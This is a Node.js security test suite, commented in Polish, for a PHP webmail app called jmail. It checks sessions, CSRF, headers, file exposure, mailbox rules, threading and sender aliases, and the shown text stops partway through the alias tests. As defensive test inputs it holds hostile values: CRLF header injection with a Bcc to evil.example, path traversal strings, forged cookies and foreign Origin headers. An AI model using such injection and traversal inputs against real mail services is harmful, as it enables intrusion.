// Testy funkcjonalne i bezpieczeństwa jmail na PRAWDZIWYM serwerze IMAP/SMTP.
// Wymaga testowego serwera poczty (np. Dovecot + Postfix) z dwiema skrzynkami. Konfiguracja przez zmienne:
//   T_MAIL_HOST (mail.test.local), T_BAD_HOST (other.test.local - ten sam serwer, certyfikat NIE pasuje do nazwy),
//   T_A_USER/T_A_PASS, T_B_USER/T_B_PASS, NODE_EXTRA_CA_CERTS (CA testowego serwera)
// Wersja dla PHP: aplikacja wdrażana do /var/www/html/<katalog> (Apache + HTTPS), jak po wgraniu przez FTP.
// Uruchom:  node --test tests/api.test.mjs   (wymaga: tests/deploy.sh, Apache z HTTPS dla jmail.test.local)
import { test, describe, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { spawn, execFileSync } from 'node:child_process';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import nodemailer from 'nodemailer';

const ROOT = path.resolve(import.meta.dirname, '..');
const WEB = process.env.T_WEB || 'https://jmail.test.local';
const DEPLOY = process.env.T_DEPLOY || path.join(ROOT, 'tests', 'deploy.sh');
const HOST = process.env.T_MAIL_HOST || 'mail.test.local';
const BAD_HOST = process.env.T_BAD_HOST || 'other.test.local';
const A = { user: process.env.T_A_USER || 'alice@test.local', pass: process.env.T_A_PASS || 'alice-pass-123' };
const B = { user: process.env.T_B_USER || 'bob@test.local', pass: process.env.T_B_PASS || 'bob-pass-456' };
const MASTER_KEY = crypto.randomBytes(32).toString('base64');
const RUN = crypto.randomBytes(3).toString('hex'); // unikalny znacznik przebiegu (serwer poczty zachowuje stare maile)


// Przejście instalatora w przeglądarce: pobranie strony, "wgranie przez FTP" pliku potwierdzającego, wysłanie formularza.
async function runInstaller(base, destDir, o = {}) {
  const g = await fetch(base + 'install.php', { redirect: 'manual' });
  const html = await g.text();
  const cookie = g.headers.getSetCookie().map(c => c.split(';')[0]).join('; ');
  const code = html.match(/jmail-([0-9a-f]{20})\.txt/)?.[1];
  const csrf = html.match(/name="csrf" value="([0-9a-f]+)"/)?.[1];
  if (code && o.proof !== false) fs.writeFileSync(`${destDir}/jmail-${code}.txt`, '');
  const form = new URLSearchParams({ csrf: o.csrf ?? csrf ?? '', mail_server: o.host ?? HOST, domains: o.domains ?? '' });
  const p = await fetch(base + 'install.php', { method: 'POST', redirect: 'manual',
    headers: { cookie: o.cookie ?? cookie, 'content-type': 'application/x-www-form-urlencoded', ...(o.headers || {}) }, body: form });
  return { get: g, html, code, csrf, cookie, status: p.status, text: await p.text() };
}

// Wdrożenie "jak po wgraniu przez FTP" z gotową konfiguracją serwera poczty. withLogin: logowanie jako alice i dodanie skrzynki bob.
async function startServer(dir, extraCfg = '', withLogin = true) {
  execFileSync('bash', [DEPLOY, dir], { env: { ...process.env, EXTRA_CFG: extraCfg } });
  const base = `${WEB}/${dir}/`;
  const out = { base, dataDir: `/var/www/html/${dir}/data`, dir, client: null };
  if (withLogin) {
    out.client = new Client(base);
    const r = await out.client.login(A.user, A.pass);
    if (r.status !== 200) throw new Error('login: ' + JSON.stringify(r.data));
    const x = await out.client.req('POST', '/api/accounts', { json: { email: B.user, password: B.pass } });
    if (x.status !== 200) throw new Error('dodanie skrzynki: ' + JSON.stringify(x.data));
  }
  return out;
}
function dbFile(dataDir) {
  const name = fs.readFileSync(path.join(dataDir, 'dbname.php'), 'utf8').match(/'([^']+)'/)[1];
  return path.join(dataDir, name);
}

class Client {
  constructor(base) { this.base = base; this.cookie = ''; this.csrf = ''; this.setCookies = []; }
  async req(method, url, { json, form, headers = {}, csrf = true } = {}) {
    const h = { ...headers };
    if (this.cookie) h.cookie = this.cookie;
    if (csrf && this.csrf && method !== 'GET') h['x-csrf-token'] = this.csrf;
    let body;
    if (json !== undefined) { h['content-type'] = 'application/json'; body = JSON.stringify(json); }
    if (form) body = form;
    let full = url;
    if (url.startsWith('/api/')) { const [a, q] = url.slice(4).split('?'); full = 'api.php?r=' + encodeURIComponent(a) + (q ? '&' + q : ''); }
    else full = url.replace(/^\//, '');
    const r = await fetch(this.base + full, { method, headers: h, body, redirect: 'manual' });
    const sc = r.headers.getSetCookie();
    if (sc.length) { this.setCookies = sc; const v = sc[0].split(';')[0]; this.cookie = v.endsWith('=') ? '' : v; }
    const ct = r.headers.get('content-type') || '';
    const data = ct.includes('json') ? await r.json() : Buffer.from(await r.arrayBuffer());
    return { status: r.status, headers: r.headers, data };
  }
  async login(email, password, totp) {
    const r = await this.req('POST', '/api/login', { json: { email, password, totp } });
    if (r.status === 200) this.csrf = r.data.csrf;
    return r;
  }
}

const acc = (u, extra = {}) => ({ email: u.user, password: u.pass, ...extra });

const totp = (sec, c) => {
  const B32 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567'; let bits = 0, val = 0; const out = [];
  for (const ch of sec) { val = (val << 5) | B32.indexOf(ch); bits += 5; if (bits >= 8) { out.push((val >>> (bits - 8)) & 255); bits -= 8; } }
  const b = Buffer.alloc(8); b.writeBigUInt64BE(BigInt(c));
  const h = crypto.createHmac('sha1', Buffer.from(out)).update(b).digest(); const o = h[19] & 15;
  return String((h.readUInt32BE(o) & 0x7fffffff) % 1e6).padStart(6, '0');
};
const now = () => Math.floor(Date.now() / 30000);

// Wstrzykiwanie surowych wiadomości do skrzynki (omijając jmail) - przez uwierzytelniony SMTP
async function inject(to, raw, from = B) {
  const t = nodemailer.createTransport({ host: HOST, port: 465, secure: true, auth: { user: from.user, pass: from.pass } });
  await t.sendMail({ envelope: { from: from.user, to }, raw });
  t.close();
}
const sleep = ms => new Promise(r => setTimeout(r, ms));
async function waitFor(fn, ms = 8000) {
  const end = Date.now() + ms;
  for (;;) { const v = await fn(); if (v) return v; if (Date.now() > end) throw new Error('timeout waitFor'); await sleep(250); }
}

let S, S2, jarek, intruz, accA, accB;

before(async () => {
  S = await startServer('jtest1');
  // S2: ten sam serwer, ale przez STARTTLS (143/587)
  S2 = await startServer('jtest2', `    'mail_imap' => 'starttls:143',\n    'mail_smtp' => 'starttls:587',`, false);
  jarek = S.client; // alice (skrzynka główna, id 1) + bob (dodatkowa, id 2)
  accA = { id: 1 }; accB = { id: 2 };
  intruz = new Client(S.base); // osobna sesja: tylko bob
  const r = await intruz.login(B.user, B.pass);
  if (r.status !== 200) throw new Error('intruz: ' + JSON.stringify(r.data));
});
after(() => {});

// =====================================================================================
describe('Logowanie i sesje', () => {
  test('brak sesji -> 401 na API', async () => {
    const r = await new Client(S.base).req('GET', '/api/accounts');
    assert.equal(r.status, 401);
  });
  test('złe hasło i nieistniejąca skrzynka dają ten sam komunikat (brak enumeracji)', async () => {
    const a = await new Client(S.base).login(A.user, 'zle-haslo');
    const b = await new Client(S.base).login('nie-ma-takiej@test.local', 'zle-haslo');
    const c = await new Client(S.base).login('alice@evil.example', 'zle-haslo');
    assert.equal(a.status, 401); assert.equal(b.status, 401);
    assert.equal(a.data.error, b.data.error);
    assert.equal(c.status, 400, 'obca domena: odrzucona bez pytania serwera poczty');
  });
  test('logowanie wymaga poprawnego adresu, hasła i nie zdradza szczegółów', async () => {
    for (const email of ['', 'nie-adres', 'alice@test.local\r\nX', '<a>@test.local', 'a'.repeat(300) + '@test.local']) {
      assert.equal((await new Client(S.base).login(email, 'x')).status, 400, JSON.stringify(email));
    }
    for (const pw of ['', null, 123, 'x'.repeat(1001)]) {
      assert.equal((await new Client(S.base).login(A.user, pw)).status, 400, JSON.stringify(pw));
    }
  });
  test('poprawne logowanie ustawia bezpieczne cookie; adres bez rozróżniania wielkości liter', async () => {
    const c = new Client(S.base);
    const r = await c.login('  ALICE@Test.Local ', A.pass);
    assert.equal(r.status, 200); assert.equal(r.data.email, A.user);
    const sc = c.setCookies[0];
    assert.match(sc, /HttpOnly/i); assert.match(sc, /SameSite=Strict/i); assert.match(sc, /path=\//i); assert.match(sc, /; secure/i); assert.match(sc, /^__Host-/);
    assert.ok(c.csrf.length >= 24);
  });
  test('/api/me zwraca tylko adres i dane publiczne (bez haseł, hashy, sekretów)', async () => {
    const r = await jarek.req('GET', '/api/me');
    assert.equal(r.status, 200); assert.equal(r.data.email, A.user);
    for (const k of Object.keys(r.data)) assert.ok(['appName', 'csrf', 'email', 'twofa', 'mailServer', 'mailDomains'].includes(k), k);
    assert.doesNotMatch(JSON.stringify(r.data), new RegExp(A.pass + '|' + B.pass + '|v1:'));
  });
  test('login z dodatkowymi polami (serwer, port, użytkownik) ignoruje je', async () => {
    const c = new Client(S.base);
    const r = await c.req('POST', '/api/login', { json: { email: A.user, password: A.pass, imap_host: '127.0.0.1', imap_port: 25, imap_security: 'none',
      smtp_host: 'evil.example', username: B.user, allow_invalid_cert: true } });
    assert.equal(r.status, 200);
    assert.equal((await c.req('GET', '/api/me')).data.email, A.user);
    assert.equal((await c.req('GET', '/api/accounts/1/folders')).status, 200);
  });
  test('sesja w bazie: tylko hash tokenu, zaszyfrowany blok, brak haseł skrzynek (kradzież bazy nie daje poczty)', async () => {
    const { DatabaseSync } = await import('node:sqlite');
    const db = new DatabaseSync(dbFile(S.dataDir), { readOnly: true });
    const token = decodeURIComponent(jarek.cookie.split('=')[1]);
    const rows = db.prepare('SELECT id_hash, data_enc FROM sessions').all();
    assert.ok(rows.length >= 2);
    assert.ok(rows.every(r => r.id_hash !== token && /^[0-9a-f]{64}$/.test(r.id_hash)));
    for (const r of rows) {
      const raw = Buffer.from(String(r.data_enc).replace(/^v1:/, ''), 'base64');
      assert.ok(!raw.includes(A.pass) && !raw.includes(B.pass) && !String(r.data_enc).includes(A.pass), 'hasło nie może być czytelne w bloku sesji');
      assert.ok(!raw.includes(A.user), 'adresy też są w zaszyfrowanym bloku');
    }
    const tables = db.prepare("SELECT name FROM sqlite_master WHERE type='table'").all().map(t => t.name);
    for (const t of ['users', 'accounts']) assert.ok(!tables.includes(t), `tabela ${t} nie istnieje (brak kont jmail)`);
    db.close();
    const files = fs.readdirSync(S.dataDir).filter(f => fs.statSync(path.join(S.dataDir, f)).isFile()).map(f => fs.readFileSync(path.join(S.dataDir, f)));
    for (const buf of files) { assert.ok(!buf.includes(A.pass)); assert.ok(!buf.includes(B.pass)); }
    assert.ok(!fs.readFileSync(path.join('/var/www/html', S.dir, 'config.php')).includes(A.pass));
  });
  test('wylogowanie unieważnia sesję po stronie serwera (stare cookie nie działa)', async () => {
    const c = new Client(S.base);
    await c.login(A.user, A.pass);
    const stolen = c.cookie;
    assert.equal((await c.req('POST', '/api/logout', { json: {} })).status, 200);
    const replay = new Client(S.base); replay.cookie = stolen;
    assert.equal((await replay.req('GET', '/api/me')).status, 401);
  });
  test('"wyloguj wszędzie" kończy wszystkie sesje tej skrzynki, ale nie cudze', async () => {
    const a1 = new Client(S2.base), a2 = new Client(S2.base), other = new Client(S2.base);
    await a1.login(A.user, A.pass); await a2.login(A.user, A.pass); await other.login(B.user, B.pass);
    assert.equal((await a1.req('POST', '/api/logout', { json: { everywhere: true } })).status, 200);
    assert.equal((await a2.req('GET', '/api/me')).status, 401);
    assert.equal((await other.req('GET', '/api/me')).status, 200);
  });
  test('sfałszowane / zbyt długie cookie są ignorowane', async () => {
    const c = new Client(S.base); c.cookie = '__Host-jmail_sid=' + 'A'.repeat(43);
    assert.equal((await c.req('GET', '/api/me')).status, 401);
    c.cookie = '__Host-jmail_sid=' + 'A'.repeat(5000);
    assert.equal((await c.req('GET', '/api/me')).status, 401);
  });
  test('cookie __Host- z Secure, nagłówek HSTS', async () => {
    const c = new Client(S2.base);
    const r = await c.login(A.user, A.pass);
    assert.equal(r.status, 200);
    assert.match(c.setCookies[0], /^__Host-jmail_sid=/); assert.match(c.setCookies[0], /; secure/i);
    assert.match(r.headers.get('strict-transport-security') || '', /max-age=31536000/);
  });
  test('certyfikat TLS niepasujący do nazwy serwera: logowanie odrzucone (ochrona przed MITM), bez blokady konta', async () => {
    const S5 = await startServer('jtest5', `    'mail_server' => '${BAD_HOST}',`, false);
    for (let i = 0; i < 10; i++) {
      const r = await new Client(S5.base).login(A.user, A.pass);
      assert.equal(r.status, 502, `próba ${i}`); assert.match(r.data.error, /[Cc]ertyfikat|certificate/);
    }
  });
});

// =====================================================================================
describe('CSRF i nagłówki bezpieczeństwa', () => {
  test('POST bez tokenu CSRF -> 403', async () => {
    const r = await jarek.req('POST', '/api/accounts', { json: acc(A), csrf: false });
    assert.equal(r.status, 403);
  });
  test('POST ze złym tokenem CSRF -> 403', async () => {
    const r = await jarek.req('POST', '/api/accounts', { json: acc(A), csrf: false, headers: { 'x-csrf-token': 'x'.repeat(32) } });
    assert.equal(r.status, 403);
  });
  test('token CSRF innej sesji nie działa', async () => {
    const r = await jarek.req('POST', '/api/logout', { json: {}, csrf: false, headers: { 'x-csrf-token': intruz.csrf } });
    assert.equal(r.status, 403);
  });
  test('obce Origin -> 403 (nawet z poprawnym tokenem)', async () => {
    const r = await jarek.req('POST', '/api/accounts', { json: acc(A), headers: { origin: 'https://evil.example' } });
    assert.equal(r.status, 403);
  });
  test('logowanie z obcego Origin -> 403 (login CSRF)', async () => {
    const r = await new Client(S.base).req('POST', '/api/login', { json: { email: A.user, password: A.pass }, headers: { origin: 'https://evil.example' } });
    assert.equal(r.status, 403);
  });
  test('nagłówki: CSP, nosniff, referrer, frame-ancestors, brak X-Powered-By', async () => {
    const r = await fetch(S.base + '/');
    const csp = r.headers.get('content-security-policy');
    assert.match(csp, /script-src 'self'/); assert.match(csp, /object-src 'none'/); assert.match(csp, /frame-ancestors 'none'/);
    assert.doesNotMatch(csp, /unsafe-inline|unsafe-eval/);
    assert.equal(r.headers.get('x-content-type-options'), 'nosniff');
    assert.equal(r.headers.get('referrer-policy'), 'no-referrer');
    assert.equal(r.headers.get('x-powered-by'), null);
  });
  test('pliki interfejsu mają wersję w adresie (cache/Cloudflare nie podsunie starego app.js do nowego HTML)', async () => {
    const html = await (await fetch(S.base)).text();
    const m = html.match(/src="app\.js\?v=([0-9a-f]{10})"/);
    assert.ok(m, 'app.js?v=');
    assert.match(html, new RegExp(`href="style\\.css\\?v=${m[1]}"`));
    const js = await fetch(S.base + `app.js?v=${m[1]}`);
    assert.equal(js.status, 200); assert.match(js.headers.get('content-type'), /javascript/);
    assert.match(js.headers.get('cache-control') || '', /no-cache/);
    const before = fs.readFileSync(path.join('/var/www/html', S.dir, 'app.js'));
    // zmiana pliku zmienia wersję
    const f = path.join('/var/www/html', S.dir, 'app.js');
    try {
      fs.appendFileSync(f, '\n// zmiana');
      const m2 = (await (await fetch(S.base)).text()).match(/src="app\.js\?v=([0-9a-f]{10})"/);
      assert.notEqual(m2[1], m[1]);
    } finally { fs.writeFileSync(f, before); }
  });
  test('API nie jest cache’owane', async () => {
    const r = await jarek.req('GET', '/api/me');
    assert.equal(r.headers.get('cache-control'), 'no-store');
  });
  test('pliki prywatne nie są serwowane (klucz, baza, konfiguracja, kod, biblioteki)', async () => {
    const dbName = path.basename(dbFile(S.dataDir));
    for (const p of ['config.php', 'app/key.php', 'data/dbname.php', 'data/probe.txt', `data/${dbName}`, `data/${dbName}-wal`, 'data/', 'app/',
      'app/src/Security.php', 'app/bootstrap.php', 'app/composer.json', 'app/composer.lock', 'app/vendor/composer/installed.json',
      'app/vendor/autoload.php', 'app/views/index.html', '.htaccess', '.user.ini', 'data/.htaccess', 'app/../config.php', 'app/%2e%2e/config.php']) {
      const r = await fetch(S.base + p, { redirect: 'manual' });
      const t = await r.text();
      assert.ok([403, 404].includes(r.status), `${p} -> ${r.status}`);
      assert.ok(!/return '[A-Za-z0-9+\/=]{40,}'|SQLite format|JMAIL-PROBE|password_hash/.test(t), p);
    }
  });
  test('HTTP przekierowuje na HTTPS', async () => {
    const r = await fetch(S.base.replace('https:', 'http:'), { redirect: 'manual' });
    assert.equal(r.status, 301); assert.match(r.headers.get('location'), /^https:/);
  });
  test('zbyt duże JSON -> 413, błędy nie ujawniają stosu', async () => {
    const r = await jarek.req('POST', '/api/accounts', { json: { x: 'a'.repeat(3 * 1024 * 1024) } });
    assert.equal(r.status, 413);
    assert.doesNotMatch(JSON.stringify(r.data), /at .*\.js:\d+/);
  });
});

// =====================================================================================
describe('Skrzynki w sesji (dodawanie, ustawienia, zasady serwera)', () => {
  test('domena spoza serwera jest odrzucana przy dodawaniu', async () => {
    for (const email of ['alice@evil.example', 'alice@test.local.evil.com', 'alice@sub.test.local', 'alice@test.locaI', 'alice@test.local\r\nX', 'nie-adres', '<a>@test.local']) {
      const r = await jarek.req('POST', '/api/accounts', { json: { email, password: A.pass } });
      assert.equal(r.status, 400, email);
    }
    const r = await jarek.req('POST', '/api/accounts', { json: { email: 'alice@evil.example', password: 'x' } });
    assert.match(r.data.error, /nie jest obsługiwana/);
  });
  test('/me pokazuje serwer i dozwolone domeny', async () => {
    const me = (await jarek.req('GET', '/api/me')).data;
    assert.equal(me.mailServer, HOST); assert.deepEqual(me.mailDomains, ['test.local']);
  });
  test('lista skrzynek: id sesyjne, skrzynka główna pierwsza, bez haseł i ustawień serwera', async () => {
    const r = await jarek.req('GET', '/api/accounts');
    assert.equal(r.status, 200);
    assert.deepEqual(r.data.map(a => [a.id, a.email, a.primary]), [[1, A.user, true], [2, B.user, false]]);
    for (const a of r.data) {
      assert.deepEqual(Object.keys(a).sort(), ['aliases', 'display_name', 'email', 'id', 'position', 'primary', 'save_sent', 'signature', 'templates']);
    }
    assert.doesNotMatch(JSON.stringify(r.data), new RegExp(A.pass + '|' + B.pass));
  });
  test('złe hasło do dodawanej skrzynki -> 400 (nie 401, żeby nie wylogować), nic nie zmienia', async () => {
    const r = await jarek.req('POST', '/api/accounts', { json: { email: 'alice@test.local', password: 'zle' } });
    assert.ok([400].includes(r.status), String(r.status));
    assert.equal((await jarek.req('GET', '/api/accounts')).data.length, 2);
    assert.equal((await jarek.req('GET', '/api/me')).status, 200, 'sesja nadal ważna');
  });
  test('ta sama skrzynka dwa razy jest odrzucana; podanie obcego serwera w żądaniu nic nie zmienia', async () => {
    const r = await jarek.req('POST', '/api/accounts', { json: { email: B.user, password: B.pass, imap_host: '127.0.0.1', imap_port: 25 } });
    assert.equal(r.status, 400); assert.match(r.data.error, /już dodana/);
  });
  test('dodanie i odłączenie skrzynki; skrzynki głównej odłączyć nie można; id nie są ponownie używane', async () => {
    const c = new Client(S.base);
    await c.login(A.user, A.pass);
    const add = await c.req('POST', '/api/accounts', { json: acc(B) });
    assert.equal(add.status, 200); assert.equal(add.data.id, 2); assert.equal(add.data.primary, false);
    assert.equal((await c.req('DELETE', '/api/accounts/1')).status, 400);
    assert.equal((await c.req('DELETE', '/api/accounts/2')).status, 200);
    assert.equal((await c.req('GET', '/api/accounts/2/folders')).status, 404);
    assert.equal((await c.req('DELETE', '/api/accounts/2')).status, 404);
    const again = await c.req('POST', '/api/accounts', { json: acc(B) });
    assert.equal(again.data.id, 3);
  });
  test('limit liczby skrzynek w jednej sesji', async () => {
    const src = fs.readFileSync(path.join(process.env.SRC || ROOT, 'app/src/Auth.php'), 'utf8');
    assert.match(src, /MAX_ACCOUNTS = 10/);
  });
  test('STARTTLS (143/587) gdy tak ustawiono w config.php', async () => {
    const c = new Client(S2.base);
    assert.equal((await c.login(A.user, A.pass)).status, 200);
    assert.equal((await c.req('GET', '/api/accounts/1/folders')).status, 200);
    const add = await c.req('POST', '/api/accounts', { json: acc(B) });
    assert.equal(add.status, 200, JSON.stringify(add.data));
    assert.equal((await c.req('GET', `/api/accounts/${add.data.id}/folders`)).status, 200);
  });
  test('zasady są sprawdzane przy każdym użyciu: po usunięciu domeny z config.php skrzynka jest blokowana', async () => {
    const cfg = path.join('/var/www/html', S.dir, 'config.php');
    const orig = fs.readFileSync(cfg, 'utf8');
    fs.writeFileSync(cfg, orig.replace("'allowed_domains' => ['test.local'],", "'allowed_domains' => ['inna.example'],"));
    await sleep(2500); // OPcache sprawdza zmiany plików co 2 s
    try {
      assert.equal((await jarek.req('GET', `/api/accounts/${accA.id}/folders`)).status, 403);
      const fd = new FormData(); fd.append('to', B.user); fd.append('text', 'x');
      assert.equal((await jarek.req('POST', `/api/accounts/${accA.id}/send`, { form: fd })).status, 403);
    } finally { fs.writeFileSync(cfg, orig); }
    await waitFor(async () => (await jarek.req('GET', `/api/accounts/${accA.id}/folders`)).status === 200, 12000);
  });
  test('foldery ze special-use po polsku i w kolejności', async () => {
    const r = await jarek.req('GET', `/api/accounts/${accA.id}/folders`);
    assert.equal(r.status, 200);
    const uses = r.data.map(f => f.specialUse);
    for (const u of ['\\Inbox', '\\Sent', '\\Trash', '\\Junk', '\\Archive', '\\Drafts']) assert.ok(uses.includes(u), u);
    assert.equal(r.data[0].specialUse, '\\Inbox');
  });
  test('edycja podpisu (zwykły tekst zamieniany na HTML) i jej trwałość po ponownym zalogowaniu', async () => {
    const r = await jarek.req('PUT', `/api/accounts/${accA.id}`, { json: { signature: 'Jarek\nwww.test.local' } });
    assert.equal(r.status, 200); assert.match(r.data.signature, /^Jarek<br ?\/?>\s*www\.test\.local$/);
    const c = new Client(S.base);
    await c.login(A.user, A.pass);
    assert.match((await c.req('GET', '/api/accounts')).data[0].signature, /^Jarek<br ?\/?>\s*www\.test\.local$/, 'ustawienia są przypisane do adresu, nie do sesji');
  });
});

// =====================================================================================
describe('Podpowiedzi adresów (z poczty, bez zapisu w bazie jmail)', () => {
  test('lista zawiera tych, do kogo pisałeś (Wysłane) i tych, którzy pisali (Odebrane); bez własnego adresu i adresów no-reply', async () => {
    const tag = `Podpowiedzi ${RUN}`;
    const fd = new FormData(); fd.append('to', `Bob Testowy <${B.user}>`); fd.append('cc', `kasia-${RUN}@test.local`); fd.append('subject', tag); fd.append('text', 'x');
    assert.equal((await jarek.req('POST', `/api/accounts/${accA.id}/send`, { form: fd })).status, 200);
    await inject(A.user, `From: noreply@test.local\r\nTo: ${A.user}\r\nSubject: ${tag} bot\r\n\r\nx\r\n`, B);
    await inject(A.user, `From: "Zenon Nowak" <zenon-${RUN}@test.local>\r\nTo: ${A.user}\r\nSubject: ${tag} zenon\r\n\r\nx\r\n`, B);
    await waitFor(async () => (await jarek.req('GET', `/api/accounts/${accA.id}/contacts`)).data.some(c => c.email === `zenon-${RUN}@test.local`), 10000);
    const r = await jarek.req('GET', `/api/accounts/${accA.id}/contacts`);
    assert.equal(r.status, 200);
    const by = Object.fromEntries(r.data.map(c => [c.email, c]));
    assert.ok(by[B.user].sent >= 1, 'odbiorca z Wysłanych');
    assert.ok(by[`kasia-${RUN}@test.local`].sent >= 1, 'odbiorca w DW też');
    assert.equal(by[`zenon-${RUN}@test.local`].recv, 1); assert.equal(by[`zenon-${RUN}@test.local`].sent, 0);
    assert.equal(by[`zenon-${RUN}@test.local`].name, 'Zenon Nowak');
    assert.ok(!by[A.user], 'własny adres pominięty');
    assert.ok(!by['noreply@test.local'], 'no-reply pominięty');
    const order = r.data.map(c => c.email);
    assert.ok(order.indexOf(B.user) < order.indexOf(`zenon-${RUN}@test.local`), 'najpierw ci, do których pisałeś');
    for (const c of r.data) assert.deepEqual(Object.keys(c).sort(), ['email', 'name', 'recv', 'sent']);
  });
  test('adresy nie są zapisywane w bazie ani w plikach jmail', async () => {
    const needle = Buffer.from(`zenon-${RUN}@test.local`);
    for (const f of fs.readdirSync(S.dataDir)) {
      const fp = path.join(S.dataDir, f);
      if (fs.statSync(fp).isFile()) assert.ok(!fs.readFileSync(fp).includes(needle), f);
    }
  });
  test('cudza sesja nie dostaje cudzych kontaktów; bez logowania 401; trasa tylko GET', async () => {
    assert.equal((await intruz.req('GET', `/api/accounts/2/contacts`)).status, 404);
    const mine = (await intruz.req('GET', `/api/accounts/1/contacts`)).data;
    assert.ok(!mine.some(c => c.email === `kasia-${RUN}@test.local`), 'kontakty alice niewidoczne dla sesji bob');
    assert.equal((await new Client(S.base).req('GET', '/api/accounts/1/contacts')).status, 401);
    assert.ok((await jarek.req('POST', `/api/accounts/${accA.id}/contacts`, { json: {} })).status >= 400);
  });
  test('zajętość skrzynki (quota): poprawny kształt albo null, bez 401 i bez cudzych danych', async () => {
    const r = await jarek.req('GET', `/api/accounts/${accA.id}/quota`);
    assert.equal(r.status, 200);                       // brak limitu na serwerze to nie błąd (i nie 401, bo to wylogowuje)
    assert.ok('quota' in r.data);
    if (r.data.quota) { assert.ok(r.data.quota.limit > 0 && r.data.quota.used >= 0); }
    assert.equal((await intruz.req('GET', `/api/accounts/2/quota`)).status, 404);
    assert.equal((await new Client(S.base).req('GET', '/api/accounts/1/quota')).status, 401);
  });
});

// =====================================================================================
describe('Wątki (konwersacje) grupowane po nagłówkach, bez zapisu', () => {
  const T = `Plan prac ${RUN}`;
  const mk = (id, subj, inReplyTo) => `From: Bob <${B.user}>\r\nTo: ${A.user}\r\nSubject: ${subj}\r\nMessage-ID: <${id}-${RUN}@test.local>\r\n` +
    (inReplyTo ? `In-Reply-To: <${inReplyTo}-${RUN}@test.local>\r\n` : '') + 'MIME-Version: 1.0\r\nContent-Type: text/plain; charset=utf-8\r\n\r\nTresc\r\n';
  let list, thread;
  test('łańcuch odpowiedzi, zmiana tematu w odpowiedzi i niezwiązana wiadomość', async () => {
    await inject(A.user, mk('w1', T), B);
    await inject(A.user, mk('w2', 'Re: ' + T, 'w1'), B);
    await inject(A.user, mk('w3', 'Odp: ' + T, 'w2'), B);
    await inject(A.user, mk('w4', `Zupelnie inny temat ${RUN}`, 'w1'), B);   // zmiana tematu, ale In-Reply-To wskazuje wątek
    await inject(A.user, mk('w5', `Samotna wiadomosc ${RUN}`), B);
    await waitFor(async () => (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data.messages.some(m => m.subject === `Samotna wiadomosc ${RUN}`), 12000);
    const flat = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data;
    assert.ok(!flat.threads && flat.messages.every(m => !m.thread), 'bez parametru threads lista jest płaska');
    const r = await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX&threads=1`);
    assert.equal(r.status, 200);
    list = r.data;
    assert.equal(list.threads, true);
    const mine = list.messages.filter(m => /Plan prac|Zupelnie inny|Samotna/.test(m.subject) && m.subject.includes(RUN));
    assert.equal(mine.length, 2, 'cztery powiązane wiadomości tworzą jeden wiersz, samotna drugi: ' + JSON.stringify(mine.map(m => m.subject)));
    const th = mine.find(m => m.count === 4);
    assert.ok(th, 'wątek ma 4 wiadomości');
    assert.equal(th.thread.length, 4);
    assert.equal(th.subject, `Zupelnie inny temat ${RUN}`, 'wiersz pokazuje najnowszą wiadomość wątku');
    assert.equal(th.seen, false);
    assert.equal(th.thread[0].from[0].address, B.user);
    const lone = mine.find(m => m.count == null);
    assert.ok(lone && !lone.thread);
    assert.equal(list.messages.length, new Set(list.messages.map(m => m.uid)).size, 'brak duplikatów');
    thread = th.thread;
  });
  test('GET /thread zwraca ten sam wątek dla dowolnej jego wiadomości; obce konto, brak sesji i zły folder odrzucone', async () => {
    const first = thread[0].uid, last = thread[3].uid;
    const t1 = (await jarek.req('GET', `/api/accounts/${accA.id}/thread?folder=INBOX&uid=${first}`)).data;
    const t2 = (await jarek.req('GET', `/api/accounts/${accA.id}/thread?folder=INBOX&uid=${last}`)).data;
    assert.deepEqual(t1.map(m => m.uid).sort(), thread.map(m => m.uid).sort());
    assert.deepEqual(t2.map(m => m.uid).sort(), t1.map(m => m.uid).sort());
    assert.deepEqual((await jarek.req('GET', `/api/accounts/${accA.id}/thread?folder=INBOX&uid=999999`)).data, []);
    assert.equal((await intruz.req('GET', `/api/accounts/2/thread?folder=INBOX&uid=${first}`)).status, 404);
    assert.equal((await new Client(S.base).req('GET', `/api/accounts/1/thread?folder=INBOX&uid=${first}`)).status, 401);
    assert.ok((await jarek.req('GET', `/api/accounts/${accA.id}/thread?folder=../../etc&uid=1`)).status >= 400);
    assert.ok((await jarek.req('POST', `/api/accounts/${accA.id}/thread?folder=INBOX&uid=1`, { json: {} })).status >= 400);
  });
  test('wątki obejmują też starsze strony i nie zmieniają liczby wiadomości (total = wątki + wiadomości poza oknem)', async () => {
    const flat = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX`)).data;
    const thr = (await jarek.req('GET', `/api/accounts/${accA.id}/messages?folder=INBOX&threads=1`)).data;
    assert.ok(thr.total < flat.total, `wątków (${thr.total}) mniej niż wiadomości (${flat.total})`);
  });
});

// =====================================================================================
describe('Aliasy nadawcy i szybkie odpowiedzi', () => {
  const al = `zespol-${RUN}@test.local`;
  const put = (json) => jarek.req('PUT', `/api/accounts/${accA.id}`, { json });
  test('alias z domeny konta zapisuje się i wraca w ustawieniach; obca domena, śmieci i nadmiar odrzucone', async () => {
    const ok = await put({ aliases: [{ email: al.toUpperCase(), name: "Zespół\r\nBcc: x@evil.example", sig: 'Pozdrawiam\nZespół' }, { email: al }, { email: A.user }] });
    assert.equal(ok.status, 200, JSON.stringify(ok.data));
    assert.equal(ok.data.aliases.length, 1, 'duplikat i własny adres pominięte');
    assert.equal(ok.data.aliases[0].email, al);
    assert.ok(!/[\r\n]/.test(ok.data.aliases[0].name), 'znaki nowej linii usunięte z nazwy');
    assert.equal(ok.data.aliases[0].sig, 'Pozdrawiam\nZespół');
    assert.deepEqual((await jarek.req('GET', '/api/accounts')).data.find(a => a.id === accA.id).aliases.map(a => a.email), [al]);
    for (const bad of [[{ email: 'ktos@example.com' }], [{ email: 'bez-malpy' }], [{ email: 'a b@test.local' }], [{ email: 'x\n@test.local' }], 'tekst', [{ email: `"ev il"@test.local` }],
      Array.from({ length: 11 }, (_, i) => ({ email: `a${i}-${RUN}@test.local` }))]) {
      const r = await put({ aliases: bad });
      assert.equal(r.status, 400, JSON.stringify(bad).slice(0, 80));
    }
